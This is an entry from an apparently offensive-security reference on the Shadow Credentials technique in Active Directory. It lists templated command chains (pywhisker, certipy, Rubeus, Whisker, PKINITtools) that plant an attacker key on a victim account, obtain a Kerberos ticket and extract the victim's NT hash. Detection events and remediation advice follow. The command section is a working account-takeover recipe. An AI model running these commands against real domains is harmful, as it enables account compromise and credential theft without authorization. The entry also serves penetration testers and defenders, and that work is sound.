---
id: AD-SHADOW-CREDENTIALS
title: "Shadow Credentials (msDS-KeyCredentialLink Key Trust Abuse)"
category: active-directory
attack: ["T1098", "T1556"]
platforms: ["windows", "linux", "ad"]
tags: ["kerberos", "pkinit", "key-trust", "keycredentiallink", "unpac"]
tools: ["certipy", "pywhisker", "whisker", "pkinittools", "rubeus"]
risk: high
---
# Shadow Credentials (msDS-KeyCredentialLink Key Trust Abuse)

> **ATT&CK:** T1098, T1556 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** high

## Overview

The msDS-KeyCredentialLink attribute holds raw public keys used for Windows Hello for Business key-trust (PKINIT) authentication. Any principal with write access over a user or computer object (GenericWrite/GenericAll/AddKeyCredentialLink) can add an attacker-controlled key pair to the target and then authenticate as it via PKINIT, obtaining a TGT and, through UnPAC-the-hash, the target's NT hash. It is a fast, clean takeover and persistence primitive that turns any object-write edge into full account compromise without resetting the password.

## Commands

```bash
# Add a Key Credential to the victim's msDS-KeyCredentialLink; outputs a PFX certificate and its password. Requires write control over the victim.
pywhisker.py -d <DOMAIN> -u <USER> -p '<PASSWORD>' --target '<VICTIM>' --action add
# Use the forged certificate to perform PKINIT and obtain a TGT; prints the AS-REP encryption key.
python3 gettgtpkinit.py -cert-pfx <CERT.pfx> -pfx-pass '<PFX_PASS>' <DOMAIN>/<VICTIM> <VICTIM>.ccache
# UnPAC-the-hash: recover the victim's NT hash from the PAC_CREDENTIAL_INFO using the AS-REP session key.
KRB5CCNAME=<VICTIM>.ccache python3 getnthash.py -key <AS_REP_KEY> <DOMAIN>/<VICTIM>
# Automate the full chain (add KeyCredential, PKINIT, dump NT hash) and restore the attribute afterward.
certipy-ad shadow auto -username '<USER>@<DOMAIN>' -password '<PASSWORD>' -account '<VICTIM>' -dc-ip <DC_IP>
# Windows C# equivalent; emits a ready-to-run Rubeus asktgt command using the generated certificate.
Whisker.exe add /target:'<VICTIM>' /domain:<DOMAIN> /dc:<DC_FQDN>
# Request a TGT with the forged cert and dump the NT hash via /getcredentials (UnPAC-the-hash).
Rubeus.exe asktgt /user:<VICTIM> /certificate:<BASE64_PFX> /password:'<PFX_PASS>' /getcredentials /nowrap
```

## Detection & OPSEC

adding the key is a write to the victim's msDS-KeyCredentialLink, logged as event 5136 (directory service object modified) on the DC for that attribute (and 4662 where object-access auditing covers it). The subsequent PKINIT logon shows event 4768 (TGT requested) with Certificate Information populated / pre-auth type PKINIT for an account that normally authenticates with a password - a strong anomaly, especially for a computer or privileged account. UnPAC-the-hash is offline once the TGT is held. Tools like certipy 'auto' remove the attribute afterward, which erases steady-state evidence but not the point-in-time 5136/4768 records. It touches a single object, so it is moderately quiet if scoped to one victim.

## Remediation

Audit and tighten DACLs so only authorized principals can write msDS-KeyCredentialLink (BloodHound's AddKeyCredentialLink / GenericWrite / GenericAll edges); remove broad write rights over users and computers and enforce an admin-tiering model - ACL hygiene is the real control here (Protected Users does not block this). Enable auditing (SACL) on the attribute and alert on 5136 changes to msDS-KeyCredentialLink and on 4768 PKINIT logons for accounts that should not use certificate authentication. Where Windows Hello for Business / key trust is not deployed, treat any population of Key Credentials as suspicious, and rotate the credentials/NT hash of any account whose Key Credential was tampered with.

## References

- https://attack.mitre.org/techniques/T1098/
- https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab
- https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials

